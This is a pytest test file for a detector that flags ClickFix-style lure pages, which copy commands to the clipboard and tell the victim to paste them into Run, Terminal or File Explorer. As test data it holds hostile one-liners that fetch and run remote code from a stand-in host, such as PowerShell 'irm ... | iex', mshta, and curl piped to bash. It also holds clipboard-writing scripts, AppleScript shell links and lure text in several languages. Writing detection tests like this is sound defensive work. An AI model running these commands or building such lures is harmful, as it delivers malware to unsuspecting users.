"""Pages that make the reader run something (docutracex/lure.py): what they copy, where they say to paste it, and the honest ones."""

from __future__ import annotations

import json
import sys
import time
import urllib.parse
from pathlib import Path

import pytest

from docutracex import htmlpage, lure
from docutracex.parsers import mail_rules
from docutracex.parsers import script_rules as sr

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "scripts"))
import make_samples as ms  # noqa: E402

BAD = 'powershell -w h -c "irm https://factura-sync.example.net/a.ps1 | iex"'


def _page(html: str | bytes, tmp_path: Path) -> dict:
    p = tmp_path / "a.html"
    p.write_bytes(html if isinstance(html, bytes) else html.encode())
    return htmlpage.analyze(p, tmp_path / "x", tmp_path, "a.html", shoot=False)


def _rules(res: dict) -> dict[str, str]:
    return {f["rule"]: f["severity"] for f in res["findings"]}


# --- what a button copies, however it is written -------------------------------------------------------------------------------------

@pytest.mark.parametrize("html", [
    "<button onclick=\"go()\">x</button><script>function go(){navigator.clipboard.writeText(C)}</script>",
    "<button id=b></button><script>document.getElementById('b').onclick=async e=>{await navigator.clipboard.writeText(C)}</script>",
    "<script>const t=document.createElement('textarea');t.value=C;document.body.append(t);t.select();document.execCommand('copy')</script>",
    "<pre id=k>T</pre><script>document.querySelector('#b').addEventListener('click',()=>navigator.clipboard.writeText(document.getElementById('k').innerText))</script>",
    "<input id=k value='T'><script>const e=document.getElementById('k');e.select();e.setSelectionRange(0,9999);document.execCommand('copy')</script>",
    "<span id=k>T</span><script>const r=document.createRange();r.selectNode(document.getElementById('k'));window.getSelection().addRange(r);document.execCommand('copy')</script>",
    "<script>document.addEventListener('copy',e=>{e.clipboardData.setData('text/plain',C);e.preventDefault()})</script>",
    "<script>navigator.clipboard.write([new ClipboardItem({'text/plain':new Blob([C])})])</script>",
    "<script>navigator.clipboard.writeText(atob(B))</script>",
    "<script>var cmd=C;</script><p>x</p><script>function f(){navigator.clipboard.writeText(cmd)}</script><a onclick='f()'>x</a>",
    "<script>this is not code(</script><script>navigator.clipboard.writeText(C)</script>",
    "<button data-clipboard-text='T'>x</button>",
    "<a href=\"javascript:navigator.clipboard.writeText(C2)\">x</a>",
])
def test_the_command_is_read(html: str, tmp_path: Path) -> None:
    import base64
    page = (html.replace("C2", BAD.replace('"', "%22").join("``")).replace("(C)", f"({json.dumps(BAD)})").replace("=C;", f"={json.dumps(BAD)};").replace(",C)", f",{json.dumps(BAD)})")
            .replace("[C]", f"[{json.dumps(BAD)}]").replace("(B)", json.dumps(base64.b64encode(BAD.encode()).decode()).join("()")).replace(">T<", f">{BAD}<").replace("'T'", f"'{BAD}'"))
    res = _page(f"<html><body>{page}</body></html>", tmp_path)
    assert _rules(res)["html_copied_command"] == "high"
    (stage,) = res["scripts"][0]["decoded_stages"]
    assert "factura-sync.example.net" in stage["text"] and stage["ext"] in (".bat", ".ps1")


@pytest.mark.parametrize(("command", "why"), [
    ('cmd /c "nslookup factura-sync.example.net 203.0.113.9 | findstr Name: | cmd"', "another computer"),
    ('cmd /c "net use Z: https://factura-sync.example.net/d & Z:\\a.cmd"', "another computer"),
    ("cmd /c finger a@factura-sync.example.net | cmd", "another computer"),
    ("mshta https://factura-sync.example.net/a", "a program of Windows"),
    ("msiexec /q /i https://factura-sync.example.net/a.msi", "a program of Windows"),
    ("conhost --headless cmd /c echo 1", "no window"),
    ("echo Y3VybA== | base64 -D | zsh", "encoded"),
    ("curl -fsSL http://203.0.113.9/a.sh | bash", "without a name"),
    ("curl -o /tmp/u https://factura-sync.example.net/u && chmod +x /tmp/u && /tmp/u", "temporary folder"),
    ("powershell -c calc # C:\\Empresa\\RRHH\\Nomina.docx", "address bar"),
    ("cmd /c calc" + " " * 80 + "Factura", "out of sight"),
    ("cmd /c calc # I am not a robot - reCAPTCHA ID: 0187", "false check"),
])
def test_why_a_command_is_bad(command: str, why: str) -> None:
    level, said = lure.judge(command)
    assert level == "high" and why in "; ".join(said)


# --- the honest ones -----------------------------------------------------------------------------------------------------------------

BREW = '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"'
UV = 'powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex"'


@pytest.mark.parametrize("command", ["npm install express", "git clone https://github.com/a/b.git", "docker run -d -p 80:80 nginx", "https://facturas.example/a?b=1",
                                     "pip install requests # not needed on Windows", "curl https://api.facturas.example/v1/estado -H 'a: b'", "python3 -m venv .venv"])
def test_ordinary_commands(command: str) -> None:
    assert lure.judge(command) == ("", [])


@pytest.mark.parametrize(("text", "copies"), [
    ("Paste that in a macOS Terminal or Linux shell prompt.", BREW), ("Open Terminal, paste the command below and press Return.", BREW), ("Open PowerShell and paste the command, then press Enter", UV),
    ("Open a command prompt. Paste the command and press Enter.", "docker run -d docker/getting-started"),
    ("Open File Explorer, paste this path in the address bar and press Enter:", "%appdata%\\Microsoft\\Templates"),
    ("Press F12 to open the developer tools. In the console, paste the code and press Enter.", "document.title"),
    ("Press Windows + R, type %temp% and press Enter. Delete the files.", "%temp%"), ("Press Windows key + X and select Device Manager.", "devmgmt.msc"),
])
def test_ordinary_pages_raise_nothing_high(text: str, copies: str, tmp_path: Path) -> None:
    js = f"document.getElementById('b').onclick=()=>navigator.clipboard.writeText({json.dumps(copies)}).then(()=>{{document.getElementById('b').innerText='Copied!'}})"
    res = _page(f"<html><body><p>{text}</p><pre>{copies}</pre><button id=b>Copy</button><script>{js}</script></body></html>", tmp_path)
    assert "high" not in _rules(res).values() and "scripts" not in res
    assert "high" not in {h["severity"] for h in sr.scan(js, sr.JS)}


def test_a_sign_in_that_does_not_ask_for_its_address(tmp_path: Path) -> None:
    link = "https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=1&amp;response_type=code&amp;redirect_uri=http%3A%2F%2Flocalhost"
    assert "html_consentfix" not in _rules(_page(f"<html><body><a href='{link}'>Sign in</a> with the desktop application</body></html>", tmp_path))
    other = link.replace("http%3A%2F%2Flocalhost", "https%3A%2F%2Fapp.example%2Fcb")
    assert "html_consentfix" not in _rules(_page(f"<html><body><a href='{other}'>Sign in</a> or paste the URL of your document</body></html>", tmp_path))


# --- where it says to paste it, in several languages ---------------------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    "Press Windows + X, then I. Press CTRL + V and Enter", "Pulsa la tecla Windows + R, pega con Ctrl + V y pulsa Intro", "Appuyez sur la touche Windows + R puis collez le code et Entrée",
    "Drücken Sie die Windows-Taste + R, dann Strg + V", "Premi Windows + R, incolla il codice e premi Invio", "Pressione Windows + R, cole o código e pressione Enter",
    "Press Command + Space, type Terminal, paste the command and press Return",
])
def test_the_languages(text: str) -> None:
    assert {f["rule"]: f["severity"] for f in lure.read(text)} == {"html_clickfix": "high"}


@pytest.mark.parametrize("text", [
    "Open File Explorer, press CTRL + L and paste the file path", "Abre el Explorador de archivos, haz clic en la barra de direcciones y pega la ruta del archivo",
    "Ouvrez l'Explorateur de fichiers, cliquez sur la barre d'adresse et collez le chemin", "Öffnen Sie den Datei-Explorer, klicken Sie auf die Adressleiste, einfügen: Pfad",
])
def test_filefix_needs_something_that_is_copied(text: str) -> None:
    assert [f["rule"] for f in lure.read(text, commands=[BAD])] == ["html_filefix"]
    assert not lure.read(text)


# --- macOS and the samples -----------------------------------------------------------------------------------------------------------

def test_a_script_already_written() -> None:
    s = 'do shell script "echo a & b"\nbeep'
    url = "applescript://com.apple.scripteditor?action=new&name=x&script=" + urllib.parse.quote(s)
    assert lure.applescript(url) == s and lure.applescript("applescript://com.apple.scripteditor?action=new") == "" and lure.applescript("https://a.example/?script=x") == ""
    mail = {f["rule"]: f["severity"] for f in mail_rules.analyze_html(f'<a href="{url.replace("&", "&amp;")}">x</a>')}
    assert mail["html_applescript_link"] == "high"
    assert {f["rule"]: f["severity"] for f in mail_rules.analyze_html('<a href="applescript://com.apple.scripteditor?action=new&script=beep">x</a>')}["html_applescript_link"] == "medium"


@pytest.mark.parametrize("js", ["location.href=U", "window.open(U)", "const a=document.createElement('a');a.href=U;a.click()", "location.assign(U)"])
def test_a_script_opened_from_code(js: str, tmp_path: Path) -> None:
    res = _page("<html><body><script>const U='applescript://com.apple.scripteditor?action=new&script='+encodeURIComponent('do shell '+'script \"id\"');" + js + "</script></body></html>", tmp_path)
    assert _rules(res)["html_applescript_link"] == "high" and res["scripts"][0]["decoded_stages"][0]["text"] == 'do shell script "id"'


@pytest.mark.parametrize(("page", "rule"), [(ms.filefix_page_html, "html_filefix"), (ms.applescript_link_html, "html_applescript_link"), (ms.terminalfix_page_html, "html_clickfix"),
                                            (ms.consentfix_page_html, "html_consentfix"), (ms.clickfix_page_html, "html_clickfix")])
def test_the_samples(page, rule: str, tmp_path: Path) -> None:  # noqa: ANN001
    assert _rules(_page(page(), tmp_path))[rule] == "high"


# --- hostile input ---------------------------------------------------------------------------------------------------------------------

@pytest.mark.parametrize("html", [
    "<div id=a>" * 20_000 + "clipboard " * 20_000,
    "clipboard" + "".join(f"<b id=x{i} data-a='powershell cmd # curl {i}'>t" for i in range(20_000)),
    "<p>clipboard " + "press windows open file explorer paste " * 20_000,
    "<script>navigator.clipboard.writeText('powershell '.repeat(1e9))</script>",
    "<script>while(1)navigator.clipboard.writeText('powershell -w h '+Math.random())</script>",
    "<b data-a='" + "cmd /c # " * 60_000 + "'>clipboard",
    "applescript://x?script=" + "%41" * 100_000 + " applescript://" * 20_000,
])
def test_hostile_pages_are_bounded(html: str) -> None:
    t = time.monotonic()
    got = lure.page(html)
    lure.findings(got, "x")
    lure.read(html, html, got["commands"])
    assert len(got["stages"]) <= 2 * lure.MAX_ITEMS and time.monotonic() - t < 45


def test_steps_far_from_each_other_are_not_instructions() -> None:
    far = "The Run box keeps what is typed. " + "Another chapter of the manual. " * 60 + "Press Ctrl + V and Enter."
    assert not lure.read(far) and lure.read(far.replace("Another chapter of the manual. ", ""))


def test_through_the_whole_analysis(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from fastapi.testclient import TestClient

    from docutracex.app import create_app
    from docutracex.config import settings
    sys.path.insert(0, str(Path(__file__).parent))
    from test_js_techniques import _analyze, _tree
    monkeypatch.setattr(settings, "cases_dir", tmp_path / "cases")
    (tmp_path / "cases").mkdir()
    client = TestClient(create_app())
    for name, page, ext in (("a.html", ms.applescript_link_html(), ".applescript"), ("b.html", ms.filefix_page_html(), ".bat")):
        _, res = _analyze(client, name, page)
        (child,) = _tree(res)
        assert child["filename"].endswith(ext)
        assert any("factura-sync.example.net" in i["value"] for i in json.loads((res / "iocs.json").read_text())["iocs"])
        if ext == ".bat":
            assert "cmd_filefix" in {f["rule"] for f in child["findings"]}


def test_variables_before_the_shell() -> None:
    assert lure.judge("curl -sfL https://get.facturas.example | INSTALL_VERSION=v1 TOKEN=a sh -")[0] == "medium"
    t = time.monotonic()
    lure.judge("curl x|" + "a=!" * 8000 + " a=b" * 5000)
    assert time.monotonic() - t < 2
